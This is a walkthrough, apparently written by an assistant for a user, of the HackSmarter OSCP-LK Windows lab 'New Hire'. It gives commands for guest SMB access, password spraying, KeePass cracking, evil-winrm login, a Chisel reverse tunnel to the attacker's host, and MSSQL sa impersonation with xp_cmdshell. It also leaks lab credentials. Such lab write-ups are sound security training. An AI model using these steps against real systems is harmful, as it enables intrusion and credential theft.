# New-Hire-OSCP-LK-HackSmarter-Walkthrough-Overview

Overview


New Hire is an Easy-difficulty Windows standalone machine from the HackSmarter platform, part of the OSCP-LK lab set created by LainKusanagi. The lab is a hosted version of the OSCP-LK set — machines designed in the style of PEN-200 (OSCP) labs and exams to sharpen enumeration, creative thinking, and exploitation techniques. The official description notes it is "not strictly focused on realism," but all techniques are applicable to real-world pentesting. An offline version can be purchased directly from LainKusanagi

---

### Step 1: Reconnaissance (Confirmed)

Your nmap output shows open ports: **135, 139, 445, 3389, 5985, 49668**. RDP NTLM info confirms hostname `WIN-0MTGMLVOBBO`, build `10.0.20348` .

```bash
nmap -sC -sV -p- 10.1.4.96
```

---

### Step 2: SMB Enumeration (Confirmed)

Your `smbclient -L` output confirms shares: `ADMIN$`, `C$`, **`HR`**, `IPC$`, **`IT`**. Guest access to `HR` succeeded.

```bash
smbclient //10.1.4.96/HR -N
smb: \> mget *
```

Downloaded files: `employees.eml`, `New_Employees.pdf`, `PerformanceReport.pdf`, `Recommendation.doc` .

**Fix your download error**: Your terminal used `get New_Employees.pdf` followed by `get PerformanceReport.pdf`, causing `smbclient` to save `New_Employees.pdf` as a file named `get`. Re-download correctly:

```bash
smbclient //10.1.4.96/HR -N
smb: \> get New_Employees.pdf
smb: \> get PerformanceReport.pdf
smb: \> exit
pdftotext New_Employees.pdf -
```

---

### Step 3: Credential Extraction (Confirmed)

`employees.eml` reveals:
- Temporary password: **`MegaCorp2026!`**
- Username format: `firstname.lastname` (from `fred.green@megacorp.com`)

Username list (from `New_Employees.pdf` and other documents) :

```text
lynda.smith
fred.green
alvin.glein
jen.daya
tim.torner
jose.castillo
noa.vidal
parker.mclean
luca.richter
shams.elmarakshi
```

---

### Step 4: Password Spraying (Critical Correction)

```bash
nxc smb 10.1.4.96 -u users.txt -p 'MegaCorp2026!' --continue-on-success
```

**Key correction**: `(Guest)` in output **does not mean password is valid**. Multiple writeups consistently state: `(Guest)` means authentication failed, server silently fell back to Guest account . Only results **without `(Guest)`** are genuine successful logins.

According to writeup records, `tim.torner` and `jose.castillo` are the accounts that truly authenticated successfully . `alvin.glein` and `jen.daya` show `(Guest)` and are false positives.

---

### Step 5: IT Share and KeePass

Confirm `tim.torner` has read access to `IT` share :

```bash
nxc smb 10.1.4.96 -u tim.torner -p 'MegaCorp2026!' --shares
smbclient //10.1.4.96/IT -U tim.torner%'MegaCorp2026!'
smb: \> get Database.kdb
```

---

### Step 6: Crack KeePass

```bash
keepass2john Database.kdb > keepass.hash
john --wordlist=/usr/share/wordlists/rockyou.txt keepass.hash
```

Master password: **`princess`** (6th line of rockyou.txt) .

Import `Database.kdb` using KeePassXC (Database → Import → KeePass 1 Database), extract `fred.green` password: **`7ERRI9Q0YEfvJYF`** .

---

### Step 7: WinRM Login

```bash
evil-winrm -i 10.1.4.96 -u fred.green -p '7ERRI9Q0YEfvJYF'
```

Shell: `win-0mtgmlvobbo\fred.green` .

---

### Step 8: Internal MSSQL and Tunneling

After login, check listening ports:

```powershell
netstat -ano | findstr 1433
```

MSSQL listens on 1433, but only on localhost. Use Chisel or Ligolo-ng for tunneling .

**Chisel approach**:

Kali:
```bash
chisel server -p 8000 --reverse
```

Target (after uploading `chisel.exe`):
```powershell
.\chisel.exe client <Kali_IP>:8000 R:1433:127.0.0.1:1433
```

---

### Step 9: MSSQL Impersonation Escalation

```bash
impacket-mssqlclient 'fred.green:7ERRI9Q0YEfvJYF'@127.0.0.1 -windows-auth
```

```sql
enum_impersonate
```

**Finding**: `fred.green` has **IMPERSONATE** permission on `sa` login .

```sql
exec_as_login sa
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
enable_xp_cmdshell
xp_cmdshell whoami
```

Output: **`win-0mtgmlvobbo\sysadmin`** .

---

### Step 10: Recover sysadmin Password from `ssh.lnk`

```sql
xp_cmdshell "dir C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents"
xp_cmdshell "copy C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk C:\ProgramData\"
```

Download via WinRM session:

```powershell
download C:\ProgramData\ssh.lnk
```

Parse with `lnkinfo` or `LnkParse3` :

```bash
lnkinfo ssh.lnk
```

Command-line arguments contain: `admin@10.0.0.1 -p RRxcgEJSpZPnQAR90`.

**Final password**: **`RRxcgEJSpZPnQAR90`**

Verify:

```bash
evil-winrm -i 10.1.4.96 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
```

---

### Attack Path Summary

| Step | Action | Result |
|---|---|---|
| 1 | Guest SMB → HR share | `employees.eml` leaks `MegaCorp2026!` |
| 2 | Password spray | `tim.torner` / `jose.castillo` valid (ignore `(Guest)`) |
| 3 | `tim.torner` → IT share | `Database.kdb` |
| 4 | Crack KeePass | `princess` → `fred.green:7ERRI9Q0YEfvJYF` |
| 5 | WinRM as `fred.green` | Internal MSSQL 1433 discovered |
| 6 | Chisel/Ligolo tunnel | MSSQL reachable on localhost |
| 7 | MSSQL `enum_impersonate` | `fred.green` can impersonate `sa` |
| 8 | `exec_as_login sa` + `xp_cmdshell` | Commands as `sysadmin` |
| 9 | Read `ssh.lnk` | Plaintext password `RRxcgEJSpZPnQAR90` |

**Note**: Some writeups mention that after obtaining `sysadmin`, you can further escalate to `NT AUTHORITY\SYSTEM` via GodPotato (using `SeImpersonatePrivilege`), but the lab's stated goal is the `sysadmin` password itself .
